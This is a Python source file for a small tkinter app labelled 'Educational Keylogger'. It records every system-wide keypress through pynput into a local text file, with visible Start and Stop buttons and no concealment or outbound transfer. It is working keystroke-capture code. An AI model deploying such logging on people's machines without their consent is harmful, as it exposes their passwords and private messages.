import tkinter as tk
from pynput import keyboard

class KeyloggerApp:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("Educational Keylogger")
        self.root.geometry("300x150")

        self.start_button = tk.Button(self.root, text="Start Logging", command=self.start_logging, width=20, height=2)
        self.start_button.pack(pady=10)

        self.stop_button = tk.Button(self.root, text="Stop Logging", command=self.stop_logging, width=20, height=2, state=tk.DISABLED)
        self.stop_button.pack(pady=10)

        self.status_label = tk.Label(self.root, text="Status: Stopped")
        self.status_label.pack(pady=10)

        self.listener = None
        self.logging = False

    def start_logging(self):
        self.logging = True
        self.start_button.config(state=tk.DISABLED)
        self.stop_button.config(state=tk.NORMAL)
        self.status_label.config(text="Status: Logging...")
        self.listener = keyboard.Listener(on_press=self.on_press)
        self.listener.start()

    def stop_logging(self):
        self.logging = False
        self.start_button.config(state=tk.NORMAL)
        self.stop_button.config(state=tk.DISABLED)
        self.status_label.config(text="Status: Stopped")
        if self.listener:
            self.listener.stop()

    def on_press(self, key):
        if self.logging:
            try:
                # Regular character keys
                with open('keystrokes.txt', 'a') as f:
                    f.write(key.char)
            except AttributeError:
                # Special keys
                if key == keyboard.Key.space:
                    with open('keystrokes.txt', 'a') as f:
                        f.write(' ')
                elif key == keyboard.Key.enter:
                    with open('keystrokes.txt', 'a') as f:
                        f.write('\n')
                elif key == keyboard.Key.tab:
                    with open('keystrokes.txt', 'a') as f:
                        f.write('\t')
                elif key == keyboard.Key.backspace:
                    with open('keystrokes.txt', 'a') as f:
                        f.write('[BACKSPACE]')
                else:
                    with open('keystrokes.txt', 'a') as f:
                        f.write(f'[{key}]')

    def run(self):
        self.root.mainloop()

if __name__ == "__main__":
    app = KeyloggerApp()
    app.run()